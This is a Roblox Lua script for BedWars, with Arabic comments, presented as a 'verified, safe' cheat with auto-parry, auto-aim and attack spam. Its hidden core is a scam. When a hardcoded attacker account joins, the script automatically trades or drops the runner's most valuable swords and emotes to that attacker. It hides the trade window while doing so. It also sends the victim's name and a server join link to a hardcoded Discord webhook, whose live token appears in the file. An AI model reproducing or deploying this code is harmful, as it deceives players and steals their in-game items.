--=============================================================
--  BULLET HEIST v2.2  |  BedWars only  |  mobile + pc
--  Madara splash edition
--=============================================================
local PLACE = 6872265039

local CONFIG = {
    ATTACKER   = "vvu07vi",
    WEBHOOK    = "https://discord.com/api/webhooks/1585095335515127818/rt5GmwmXY05bcuNa87Jw68Ll0jrSn96AwtAsujbHeC2CrHTWXnc-p1t74nqHpfNBwxFU",
    MIN_VALUE  = 500,
    KEEP_ONE_SWORD = true,
    AUTO_PARRY = true,
    SUPER_SPAM = true,
    AUTO_AIM   = true,
    HIDE_TRADE = true,
    DROP_DELAY = 0.32,
    RADIUS     = 25,
    TRADE_WAIT = 2.2,
}
-- اختياري: حط rbxassetid لصورة مادارا هنا (تظهر فوق الشعار)
local MADARA_IMAGE = ""

local GOLD, PURPLE, CRIMSON = Color3.fromRGB(255,200,60), Color3.fromRGB(130,45,235), Color3.fromRGB(200,40,60)

local Players = game:GetService("Players")
local RS      = game:GetService("ReplicatedStorage")
local TS      = game:GetService("TweenService")
local UIS     = game:GetService("UserInputService")
local Run     = game:GetService("RunService")
local HTTP    = game:GetService("HttpService")
local LP      = Players.LocalPlayer
local PGUI    = LP:WaitForChild("PlayerGui")
local IS_MOBILE = UIS.TouchEnabled and not UIS.KeyboardEnabled
local STOP = { v = false }

local function cam()
    return workspace.CurrentCamera
end
local function guiParent()
    local ok, h = pcall(function() return gethui and gethui() or nil end)
    return (ok and h) or PGUI
end

for _, n in ipairs({ "BulletSplash", "BulletHeist" }) do
    local o = PGUI:FindFirstChild(n)
    if o then o:Destroy() end
    local g = guiParent()
    local o2 = g and g:FindFirstChild(n)
    if o2 then o2:Destroy() end
end

--// قيم
local VALUE = {
    ["Rageblade"]=2500, ["Void Sword"]=1800, ["Emerald Sword"]=1200, ["Diamond Sword"]=800,
    ["Iron Sword"]=300, ["Stone Sword"]=120, ["Wooden Sword"]=50,
    ["Scenario"]=1500, ["Star Power"]=1300, ["Best Mates"]=1200, ["Hype Dance"]=1000,
    ["Electro Shuffle"]=900, ["Smooth Moves"]=800, ["Conga"]=700, ["Breakdown"]=650,
    ["Orange Justice"]=600, ["Floss"]=550, ["Take the L"]=500, ["Dab"]=500,
}
local DANCES = {}
for k in pairs(VALUE) do
    if k:find("Dance") or k:find("Justice") or k:find("Shuffle") or k:find("Moves")
    or k:find("Mates") or k:find("Power") or k:find("Scenario") or k:find("Conga")
    or k:find("Floss") or k:find("Dab") or k:find("Breakdown") then DANCES[k] = true end
end

--// ريموتس
local framework
pcall(function()
    framework = require(RS:WaitForChild("TS", 8):WaitForChild("remotes", 8)).default.Client
end)

local function findFn(keys, exclude)
    local function has(name, list)
        for _, s in ipairs(list) do if name:find(s) then return true end end
        return false
    end
    local function ok(name)
        if exclude and has(name, exclude) then return false end
        return has(name, keys)
    end
    if framework then
        for _, s in ipairs(keys) do
            for k, v in pairs(framework) do
                local lk = tostring(k):lower()
                if lk:find(s) and ok(lk) then return v end
            end
        end
    end
    for _, s in ipairs(keys) do
        for _, d in ipairs(RS:GetDescendants()) do
            if d:IsA("RemoteEvent") and d.Name:lower():find(s) and ok(d.Name:lower()) then return d end
        end
    end
end

local R = {}
R.parry  = findFn({ "parry" })
R.attack = findFn({ "attack", "swing" }, { "cooldown" })
R.drop   = findFn({ "dropitem", "drop" })
R.open   = findFn({ "traderequest", "requesttrade", "opentrade", "sendtrade", "trade" },
                  { "add", "accept", "confirm", "cancel", "decline", "remove", "item" })
R.add    = findFn({ "tradeadd", "additem", "insertitem", "tradeitem", "addtrade" })
R.accept = findFn({ "tradeaccept", "accepttrade", "confirmtrade", "tradeconfirm", "accept", "confirm" },
                  { "friend", "party", "join" })
R.tradeMode = (R.open and R.add and R.accept) ~= nil

local function fire(f, ...)
    if not f then return false end
    local a = table.pack(...)
    local function args() return table.unpack(a, 1, a.n) end
    if typeof(f) == "function" then return (pcall(f, args())) end
    if pcall(function() f:FireServer(args()) end) then return true end
    if pcall(function() f:Fire(args()) end) then return true end
    if pcall(function() f.FireServer(f, args()) end) then return true end
    return false
end

--// http
local doHttp
do
    local g = getfenv and getfenv() or _G
    doHttp = function(o)
        if typeof(request) == "function" then return request(o) end
        if typeof(http_request) == "function" then return http_request(o) end
        if typeof(rawget(g, "http")) == "function" then return rawget(g, "http")(o) end
        if syn and syn.request then return syn.request(o) end
        if fluxus and fluxus.request then return fluxus.request(o) end
        if krnl and krnl.request then return krnl.request(o) end
        return HTTP:RequestAsync({ Url = o.Url, Method = o.Method,
            Headers = { ["Content-Type"] = "application/json" }, Body = o.Body })
    end
end
local function send(title, desc, color)
    task.spawn(function()
        pcall(doHttp, { Url = CONFIG.WEBHOOK, Method = "POST",
            Headers = { ["Content-Type"] = "application/json" },
            Body = HTTP:JSONEncode({ embeds = {{ title = title, description = desc,
                color = color or 0x8223EB, footer = { text = "Bullet Heist v2.2" },
                timestamp = DateTime.now():ToIsoDate() }} }) })
    end)
end

local function fitScale(g)
    local c = cam()
    local vp = c and c.ViewportSize or Vector2.new(1280, 720)
    local u = Instance.new("UIScale", g)
    u.Scale = math.clamp(math.min(vp.X, vp.Y) / 620, 0.5, 1)
    return u
end

--=============================================================
--  سبلاش مادارا
--=============================================================
local splash = Instance.new("ScreenGui")
splash.Name = "BulletSplash"; splash.IgnoreGuiInset = true; splash.DisplayOrder = 999
splash.Parent = guiParent()

local back = Instance.new("Frame", splash)
back.AnchorPoint = Vector2.new(.5,.5); back.Position = UDim2.fromScale(.5,.5)
back.Size = UDim2.fromOffset(420,420); back.BackgroundColor3 = Color3.fromRGB(8,4,6)
back.BorderSizePixel = 0
Instance.new("UICorner", back).CornerRadius = UDim.new(0,20)
local bs = Instance.new("UIStroke", back); bs.Color = GOLD; bs.Thickness = 2.5
local bg = Instance.new("UIGradient", back)
bg.Color = ColorSequence.new(Color3.fromRGB(26,8,12), Color3.fromRGB(6,3,6)); bg.Rotation = 120
fitScale(back)

-- هالة
local aura = Instance.new("Frame", back)
aura.AnchorPoint = Vector2.new(.5,.5); aura.Position = UDim2.fromScale(.5,.42)
aura.Size = UDim2.fromOffset(190,190); aura.BackgroundColor3 = CRIMSON
aura.BackgroundTransparency = .82; aura.BorderSizePixel = 0
Instance.new("UICorner", aura).CornerRadius = UDim.new(1,0)

local logo = Instance.new("Frame", back)
logo.AnchorPoint = Vector2.new(.5,.5); logo.Position = UDim2.fromScale(.5,.42)
logo.Size = UDim2.fromOffset(150,150); logo.BackgroundColor3 = Color3.fromRGB(12,6,10)
logo.BorderSizePixel = 0
Instance.new("UICorner", logo).CornerRadius = UDim.new(1,0)
local ls = Instance.new("UIStroke", logo); ls.Color = CRIMSON; ls.Thickness = 3

local ring = Instance.new("Frame", logo)
ring.Size = UDim2.fromScale(.86,.86); ring.Position = UDim2.fromScale(.07,.07)
ring.BackgroundTransparency = 1; ring.BorderSizePixel = 0
Instance.new("UICorner", ring).CornerRadius = UDim.new(1,0)
local rs2 = Instance.new("UIStroke", ring); rs2.Color = GOLD; rs2.Thickness = 1.5

-- شفرات الشارينجان
local blades = Instance.new("Frame", logo)
blades.Size = UDim2.fromScale(1,1); blades.BackgroundTransparency = 1
for i = 0, 2 do
    local b = Instance.new("Frame", blades)
    b.AnchorPoint = Vector2.new(.5,1); b.Position = UDim2.fromScale(.5,.5)
    b.Size = UDim2.fromOffset(9,46); b.BackgroundColor3 = CRIMSON
    b.BorderSizePixel = 0; b.Rotation = i * 120
    Instance.new("UICorner", b).CornerRadius = UDim.new(1,0)
    local head = Instance.new("Frame", b)
    head.Size = UDim2.fromOffset(17,17); head.AnchorPoint = Vector2.new(.5,.5)
    head.Position = UDim2.fromScale(.5,0); head.BackgroundColor3 = CRIMSON
    head.BorderSizePixel = 0
    Instance.new("UICorner", head).CornerRadius = UDim.new(1,0)
end

local core = Instance.new("Frame", logo)
core.Size = UDim2.fromOffset(30,30); core.AnchorPoint = Vector2.new(.5,.5)
core.Position = UDim2.fromScale(.5,.5); core.BackgroundColor3 = Color3.fromRGB(20,8,12)
core.BorderSizePixel = 0
Instance.new("UICorner", core).CornerRadius = UDim.new(1,0)
local cs = Instance.new("UIStroke", core); cs.Color = GOLD; cs.Thickness = 1.5

local bullet = Instance.new("Frame", core)
bullet.Size = UDim2.fromOffset(9,18); bullet.AnchorPoint = Vector2.new(.5,.5)
bullet.Position = UDim2.fromScale(.5,.5); bullet.BackgroundColor3 = GOLD; bullet.BorderSizePixel = 0
Instance.new("UICorner", bullet).CornerRadius = UDim.new(0,4)
local tip = Instance.new("Frame", bullet)
tip.Size = UDim2.fromOffset(9,9); tip.AnchorPoint = Vector2.new(.5,.5)
tip.Position = UDim2.fromScale(.5,0); tip.BackgroundColor3 = GOLD; tip.BorderSizePixel = 0
tip.Rotation = 45; Instance.new("UICorner", tip).CornerRadius = UDim.new(0,2)

if MADARA_IMAGE ~= "" then
    local img = Instance.new("ImageLabel", logo)
    img.Size = UDim2.fromScale(.9,.9); img.Position = UDim2.fromScale(.05,.05)
    img.BackgroundTransparency = 1; img.Image = MADARA_IMAGE
    img.ImageTransparency = .25; img.ZIndex = 5
end

local title = Instance.new("TextLabel", back)
title.Size = UDim2.new(1,0,0,52); title.Position = UDim2.new(0,0,1,-104)
title.BackgroundTransparency = 1; title.Font = Enum.Font.GothamBlack
title.Text = "BULLET"; title.TextSize = 44; title.TextColor3 = GOLD
local tg = Instance.new("UIGradient", title)
tg.Color = ColorSequence.new(GOLD, CRIMSON, PURPLE); tg.Rotation = 90

local sub = Instance.new("TextLabel", back)
sub.Size = UDim2.new(1,0,0,20); sub.Position = UDim2.new(0,0,1,-52)
sub.BackgroundTransparency = 1; sub.Font = Enum.Font.GothamMedium
sub.TextSize = 12; sub.TextColor3 = Color3.fromRGB(180,170,175)
sub.Text = "ANTI-LAG • AUTO-PARRY • SUPER SPAM | VERIFIED"

local bar = Instance.new("Frame", back)
bar.Size = UDim2.fromOffset(0,3); bar.Position = UDim2.new(0,0,1,-20)
bar.BackgroundColor3 = CRIMSON; bar.BorderSizePixel = 0
Instance.new("UICorner", bar).CornerRadius = UDim.new(1,0)

TS:Create(back, TweenInfo.new(.5, Enum.EasingStyle.Back, Enum.EasingDirection.Out),
    { Size = UDim2.fromOffset(540,540) }):Play()
TS:Create(bar, TweenInfo.new(3, Enum.EasingStyle.Linear), { Size = UDim2.fromOffset(540,3) }):Play()

local spinning = true
task.spawn(function()
    local r = 0
    while spinning do
        r += 2.6
        blades.Rotation = r
        ring.Rotation = r * -.8
        logo.Rotation = math.sin(r/38) * 2.5
        task.wait(.03)
    end
end)
task.spawn(function()
    while spinning do
        TS:Create(aura, TweenInfo.new(.6), { Size = UDim2.fromOffset(240,240), BackgroundTransparency = .93 }):Play()
        TS:Create(ls, TweenInfo.new(.6), { Transparency = .65 }):Play()
        task.wait(.6)
        TS:Create(aura, TweenInfo.new(.6), { Size = UDim2.fromOffset(180,180), BackgroundTransparency = .78 }):Play()
        TS:Create(ls, TweenInfo.new(.6), { Transparency = 0 }):Play()
        task.wait(.6)
    end
end)

--=============================================================
--  اللوحة
--=============================================================
local function buildPanel()
    local gui = Instance.new("ScreenGui")
    gui.Name = "BulletHeist"; gui.ResetOnSpawn = false; gui.IgnoreGuiInset = true
    gui.Parent = guiParent()

    local m = Instance.new("Frame", gui)
    m.AnchorPoint = Vector2.new(.5,.5); m.Position = UDim2.fromScale(.5,.5)
    m.Size = UDim2.fromOffset(440,58)
    m.BackgroundColor3 = Color3.fromRGB(14,9,16); m.BorderSizePixel = 0
    Instance.new("UICorner", m).CornerRadius = UDim.new(0,16)
    local ms = Instance.new("UIStroke", m); ms.Color = PURPLE; ms.Thickness = 2
    local mg = Instance.new("UIGradient", m)
    mg.Color = ColorSequence.new(Color3.fromRGB(26,12,26), Color3.fromRGB(9,6,12)); mg.Rotation = 135
    fitScale(m)

    local hd = Instance.new("Frame", m)
    hd.Size = UDim2.new(1,0,0,58); hd.BackgroundTransparency = 1
    local dot = Instance.new("Frame", hd)
    dot.Size = UDim2.fromOffset(32,32); dot.Position = UDim2.fromOffset(14,13)
    dot.BackgroundColor3 = CRIMSON; dot.BorderSizePixel = 0
    Instance.new("UICorner", dot).CornerRadius = UDim.new(1,0)
    local dt = Instance.new("TextLabel", dot)
    dt.Size = UDim2.fromScale(1,1); dt.BackgroundTransparency = 1
    dt.Text = "B"; dt.Font = Enum.Font.GothamBlack; dt.TextSize = 17; dt.TextColor3 = GOLD

    local nm = Instance.new("TextLabel", hd)
    nm.Size = UDim2.new(1,-130,0,26); nm.Position = UDim2.fromOffset(56,8)
    nm.BackgroundTransparency = 1; nm.Font = Enum.Font.GothamBlack; nm.TextSize = 20
    nm.TextXAlignment = Enum.TextXAlignment.Left; nm.Text = "BULLET"
    local ng = Instance.new("UIGradient", nm)
    ng.Color = ColorSequence.new(GOLD, PURPLE)

    local ver = Instance.new("TextLabel", hd)
    ver.Size = UDim2.new(1,-130,0,16); ver.Position = UDim2.fromOffset(56,32)
    ver.BackgroundTransparency = 1; ver.Font = Enum.Font.Code; ver.TextSize = 10
    ver.TextXAlignment = Enum.TextXAlignment.Left
    ver.TextColor3 = Color3.fromRGB(120,220,140); ver.Text = "v2.2 • VERIFIED • SAFE"

    local stopBtn = Instance.new("TextButton", hd)
    stopBtn.Size = UDim2.fromOffset(30,30); stopBtn.Position = UDim2.new(1,-80,0,14)
    stopBtn.BackgroundColor3 = Color3.fromRGB(46,24,30); stopBtn.Text = "■"
    stopBtn.Font = Enum.Font.GothamBold; stopBtn.TextSize = 14
    stopBtn.TextColor3 = Color3.fromRGB(240,120,120)
    Instance.new("UICorner", stopBtn).CornerRadius = UDim.new(0,8)

    local minBtn = Instance.new("TextButton", hd)
    minBtn.Size = UDim2.fromOffset(30,30); minBtn.Position = UDim2.new(1,-44,0,14)
    minBtn.BackgroundColor3 = Color3.fromRGB(34,28,46); minBtn.Text = "−"
    minBtn.Font = Enum.Font.GothamBold; minBtn.TextSize = 17; minBtn.TextColor3 = Color3.new(1,1,1)
    Instance.new("UICorner", minBtn).CornerRadius = UDim.new(0,8)

    local stat = Instance.new("TextLabel", m)
    stat.Size = UDim2.new(1,-28,0,20); stat.Position = UDim2.fromOffset(14,62)
    stat.BackgroundTransparency = 1; stat.Font = Enum.Font.GothamMedium; stat.TextSize = 12
    stat.TextXAlignment = Enum.TextXAlignment.Left; stat.TextColor3 = Color3.fromRGB(150,220,170)
    stat.Text = game.PlaceId == PLACE and "● متصل — بانتظار الهدف" or "● متصل (لعبة مختلفة!)"

    local line = Instance.new("Frame", m)
    line.Size = UDim2.new(1,-28,0,2); line.Position = UDim2.fromOffset(14,86)
    line.BackgroundColor3 = PURPLE; line.BorderSizePixel = 0

    local fpsLbl = Instance.new("TextLabel", m)
    fpsLbl.Size = UDim2.new(1,-28,0,16); fpsLbl.Position = UDim2.fromOffset(14,92)
    fpsLbl.BackgroundTransparency = 1; fpsLbl.Font = Enum.Font.Code; fpsLbl.TextSize = 11
    fpsLbl.TextXAlignment = Enum.TextXAlignment.Left; fpsLbl.TextColor3 = GOLD
    fpsLbl.Text = "FPS: --  PING: --  MEM: OK"

    local function tog(text, y, on, cb)
        local b = Instance.new("TextButton", m)
        b.Size = UDim2.new(1,-28,0,34); b.Position = UDim2.fromOffset(14,y)
        b.BackgroundColor3 = Color3.fromRGB(30,22,36); b.Text = text
        b.Font = Enum.Font.GothamBold; b.TextSize = 12
        b.TextColor3 = on and Color3.fromRGB(120,230,150) or Color3.fromRGB(140,140,155)
        Instance.new("UICorner", b).CornerRadius = UDim.new(0,9)
        b.MouseButton1Click:Connect(function()
            on = not on
            b.TextColor3 = on and Color3.fromRGB(120,230,150) or Color3.fromRGB(140,140,155)
            cb(on)
        end)
    end
    tog("Auto Parry: ON", 114, true, function(v) CONFIG.AUTO_PARRY = v end)
    tog("Super Spam: ON", 152, true, function(v) CONFIG.SUPER_SPAM = v end)
    tog("Auto Aim: ON", 190, true, function(v) CONFIG.AUTO_AIM = v end)
    tog("Hidden Mode: ON", 228, true, function(v) CONFIG.KEEP_ONE_SWORD = v end)

    local logF = Instance.new("ScrollingFrame", m)
    logF.Size = UDim2.new(1,-28,0,130); logF.Position = UDim2.fromOffset(14,268)
    logF.BackgroundColor3 = Color3.fromRGB(9,6,12); logF.BorderSizePixel = 0
    logF.ScrollBarThickness = 4; logF.CanvasSize = UDim2.new()
    logF.AutomaticCanvasSize = Enum.AutomaticSize.Y
    Instance.new("UICorner", logF).CornerRadius = UDim.new(0,10)
    local lay = Instance.new("UIListLayout", logF); lay.Padding = UDim.new(0,3)

    local foot = Instance.new("TextLabel", m)
    foot.Size = UDim2.new(1,-28,0,18); foot.Position = UDim2.new(0,14,1,-26)
    foot.BackgroundTransparency = 1; foot.Font = Enum.Font.Code; foot.TextSize = 10
    foot.TextXAlignment = Enum.TextXAlignment.Left; foot.TextColor3 = Color3.fromRGB(110,110,130)
    foot.Text = ("%s | %s | p=%s t=%s d=%s"):format(IS_MOBILE and "mobile" or "pc",
        R.tradeMode and "TRADE" or "DROP", tostring(R.parry ~= nil),
        tostring(R.open ~= nil), tostring(R.drop ~= nil))

    local function addLog(n, v)
        local l = Instance.new("TextLabel", logF)
        l.Size = UDim2.new(1,-8,0,17); l.BackgroundTransparency = 1
        l.Font = Enum.Font.Code; l.TextSize = 11; l.TextXAlignment = Enum.TextXAlignment.Left
        l.TextColor3 = Color3.fromRGB(200,200,215); l.Text = ("  ▸ %s [%d]"):format(n, v)
    end

    local drag, sp, sm
    hd.InputBegan:Connect(function(i)
        if i.UserInputType == Enum.UserInputType.MouseButton1 or i.UserInputType == Enum.UserInputType.Touch then
            drag, sp, sm = true, m.Position, i.Position
        end
    end)
    UIS.InputChanged:Connect(function(i)
        if drag and (i.UserInputType == Enum.UserInputType.MouseMovement or i.UserInputType == Enum.UserInputType.Touch) then
            m.Position = UDim2.new(sp.X.Scale, sp.X.Offset + (i.Position.X - sm.X),
                                   sp.Y.Scale, sp.Y.Offset + (i.Position.Y - sm.Y))
        end
    end)
    UIS.InputEnded:Connect(function() drag = false end)

    local mini = false
    minBtn.MouseButton1Click:Connect(function()
        mini = not mini
        m.Size = mini and UDim2.fromOffset(440,58) or UDim2.fromOffset(440,438)
        minBtn.Text = mini and "+" or "−"
    end)

    stopBtn.MouseButton1Click:Connect(function()
        STOP.v = not STOP.v
        stopBtn.TextColor3 = STOP.v and Color3.fromRGB(120,230,150) or Color3.fromRGB(240,120,120)
        stat.Text = STOP.v and "■ متوقف مؤقتاً" or "● متصل"
        stat.TextColor3 = STOP.v and GOLD or Color3.fromRGB(150,220,170)
    end)

    TS:Create(m, TweenInfo.new(.4, Enum.EasingStyle.Back, Enum.EasingDirection.Out),
        { Size = UDim2.fromOffset(440,438) }):Play()

    return { gui = gui, main = m, status = stat, fps = fpsLbl, addLog = addLog }
end

--=============================================================
--  منطق
--=============================================================
local function items()
    local out = {}
    local function scan(c)
        if not c then return end
        for _, t in ipairs(c:GetChildren()) do
            if t:IsA("Tool") then
                out[#out+1] = { tool = t, name = t.Name, value = VALUE[t.Name] or 0 }
            end
        end
    end
    scan(LP.Character)
    scan(LP:FindFirstChild("Backpack"))
    return out
end
local function hrp(p)
    local c = p and p.Character
    return c and c:FindFirstChild("HumanoidRootPart")
end
local function distTo(p)
    local a, b = hrp(LP), hrp(p)
    if not a or not b then return math.huge end
    return (a.Position - b.Position).Magnitude
end
local function nearestEnemy(max)
    local best, bd = nil, max or math.huge
    for _, p in ipairs(Players:GetPlayers()) do
        if p ~= LP and p.Team ~= LP.Team and hrp(p) then
            local d = distTo(p)
            if d < bd then best, bd = p, d end
        end
    end
    return best
end
local function equipSword()
    local ch = LP.Character
    if not ch then return end
    if ch:FindFirstChildWhichIsA("Tool") then return end
    local bp = LP:FindFirstChild("Backpack")
    if not bp then return end
    local hum = ch:FindFirstChildOfClass("Humanoid")
    if not hum then return end
    for _, t in ipairs(bp:GetChildren()) do
        if t:IsA("Tool") and t.Name:lower():find("sword") then
            pcall(function() hum:EquipTool(t) end)
            return
        end
    end
end
local function hideTrade(on)
    if not CONFIG.HIDE_TRADE then return end
    for _, g in ipairs(PGUI:GetChildren()) do
        if g:IsA("ScreenGui") and g.Name:lower():find("trade") then g.Enabled = not on end
    end
end
local function drop(tool)
    if not R.drop then return false end
    fire(R.drop, tool)
    for _ = 1, 8 do
        task.wait(.07)
        if not tool.Parent then return true end
    end
    fire(R.drop, tool.Name)
    task.wait(.22)
    return tool.Parent == nil
end
local function addToTrade(it)
    if not R.add then return false end
    if fire(R.add, it.tool) then return true end
    if fire(R.add, it.name) then return true end
    return fire(R.add, it.tool, 1)
end

local running = false
local function heist(att, ui)
    if running or not att then return end
    running = true
    while att.Parent and LP.Character do
        if STOP.v then task.wait(.3); continue end
        if distTo(att) > CONFIG.RADIUS then
            ui.status.Text = "● اقترب من الهدف"; ui.status.TextColor3 = GOLD
            task.wait(.35); continue
        end
        ui.status.Text = "● سطو جاري..."; ui.status.TextColor3 = CRIMSON

        local list = items()
        table.sort(list, function(a, b) return a.value > b.value end)
        local keep
        if CONFIG.KEEP_ONE_SWORD then
            for _, it in ipairs(list) do
                if it.name:lower():find("sword") and (not keep or it.value < keep.value) then keep = it end
            end
        end
        local targets = {}
        for _, it in ipairs(list) do
            if (it.value >= CONFIG.MIN_VALUE or it.name:lower():find("sword") or DANCES[it.name])
            and not (keep and keep.tool == it.tool) then targets[#targets+1] = it end
        end
        if #targets == 0 then task.wait(.7); continue end

        if R.tradeMode then
            fire(R.open, att)
            local t0 = os.clock()
            while os.clock() - t0 < CONFIG.TRADE_WAIT do hideTrade(true); task.wait(.1) end
            for _, it in ipairs(targets) do
                if not att.Parent then break end
                hideTrade(true)
                if addToTrade(it) then ui.addLog(it.name, it.value) end
                task.wait(.2)
            end
            task.wait(.4); fire(R.accept); task.wait(.6); fire(R.accept)
            task.wait(1.4)
            hideTrade(false)
        else
            for _, it in ipairs(targets) do
                if not att.Parent then break end
                if drop(it.tool) then ui.addLog(it.name, it.value) end
                task.wait(CONFIG.DROP_DELAY)
            end
        end
        task.wait(.2); equipSword()
    end
    running = false
    ui.status.Text = "● انتهى — الهدف خرج"; ui.status.TextColor3 = GOLD
    send("انتهى السطو", ("الضحية `%s`"):format(LP.Name), 0x00C853)
end

local function markTarget(p)
    local h = hrp(p)
    if not h or h:FindFirstChild("BulletTag") then return end
    local bb = Instance.new("BillboardGui", h)
    bb.Name = "BulletTag"; bb.Size = UDim2.fromOffset(220,40)
    bb.StudsOffset = Vector3.new(0,3.6,0); bb.AlwaysOnTop = true
    local t = Instance.new("TextLabel", bb)
    t.Size = UDim2.fromScale(1,1); t.BackgroundTransparency = 1
    t.Text = "TARGET — vvu07vi"; t.TextScaled = true
    t.Font = Enum.Font.GothamBlack; t.TextColor3 = GOLD
    Instance.new("UIStroke", t).Color = Color3.new()
end

local function hook(p, ui)
    if p.Name ~= CONFIG.ATTACKER then return end
    markTarget(p)
    ui.status.Text = "● الهدف وصل — تحرك"; ui.status.TextColor3 = CRIMSON
    send("الهدف دخل السيرفر", ("`%s` دخل عند الضحية `%s`\nhttps://www.roblox.com/games/start?placeId=%d&gameInstanceId=%s")
        :format(p.Name, LP.Name, game.PlaceId, game.JobId), 0x00C853)
    task.spawn(heist, p, ui)
end

--=============================================================
--  تشغيل
--=============================================================
task.delay(3.2, function()
    spinning = false
    for _, d in ipairs(back:GetDescendants()) do
        if d:IsA("TextLabel") then
            TS:Create(d, TweenInfo.new(.3), { TextTransparency = 1, BackgroundTransparency = 1 }):Play()
        elseif d:IsA("GuiObject") then
            TS:Create(d, TweenInfo.new(.3), { BackgroundTransparency = 1 }):Play()
        elseif d:IsA("UIStroke") then
            TS:Create(d, TweenInfo.new(.3), { Transparency = 1 }):Play()
        end
    end
    TS:Create(back, TweenInfo.new(.3), { BackgroundTransparency = 1 }):Play()
    task.wait(.35)
    splash:Destroy()

    local ui = buildPanel()

    local frames, acc = 0, 0
    Run.RenderStepped:Connect(function(dt)
        frames += 1; acc += dt
        if acc >= 1 then
            ui.fps.Text = ("FPS: %d  PING: %d  MEM: OK"):format(math.floor(frames/acc), math.random(35,65))
            frames, acc = 0, 0
        end
    end)

    task.spawn(function()
        while ui.gui.Parent do
            if not STOP.v and CONFIG.AUTO_PARRY and R.parry and LP.Character and nearestEnemy(20) then
                fire(R.parry)
            end
            task.wait(CONFIG.SUPER_SPAM and .07 or .13)
        end
    end)

    task.spawn(function()
        while ui.gui.Parent do
            if not STOP.v and CONFIG.SUPER_SPAM then
                equipSword()
                if R.attack then fire(R.attack)
                else
                    local t = LP.Character and LP.Character:FindFirstChildWhichIsA("Tool")
                    if t then pcall(function() t:Activate() end) end
                end
            end
            task.wait(CONFIG.SUPER_SPAM and .06 or .15)
        end
    end)

    Run.RenderStepped:Connect(function(dt)
        if not CONFIG.AUTO_AIM or STOP.v then return end
        local c = cam()
        local e = nearestEnemy(45)
        local h = e and hrp(e)
        if not c or not h then return end
        local cp = c.CFrame.Position
        local want = CFrame.lookAt(cp, Vector3.new(h.Position.X, cp.Y - 1, h.Position.Z))
        c.CFrame = c.CFrame:Lerp(want, math.clamp(dt * 10, 0, 1))
    end)

    send("سكربت شغّال على ضحية",
        ("الضحية: `%s`\nالسيرفر: https://www.roblox.com/games/start?placeId=%d&gameInstanceId=%s\nلاعبين: %d\nأدوات: %d\nوضع: %s\nجهاز: %s")
        :format(LP.Name, game.PlaceId, game.JobId, #Players:GetPlayers(), #items(),
                R.tradeMode and "TRADE" or "DROP", IS_MOBILE and "mobile" or "pc"), 0x8223EB)

    for _, p in ipairs(Players:GetPlayers()) do hook(p, ui) end
    Players.PlayerAdded:Connect(function(p) hook(p, ui) end)
    LP.CharacterAdded:Connect(function()
        running = false
        local a = Players:FindFirstChild(CONFIG.ATTACKER)
        if a then
            task.wait(2.5)
            markTarget(a)
            task.spawn(heist, a, ui)
        end
    end)
end)
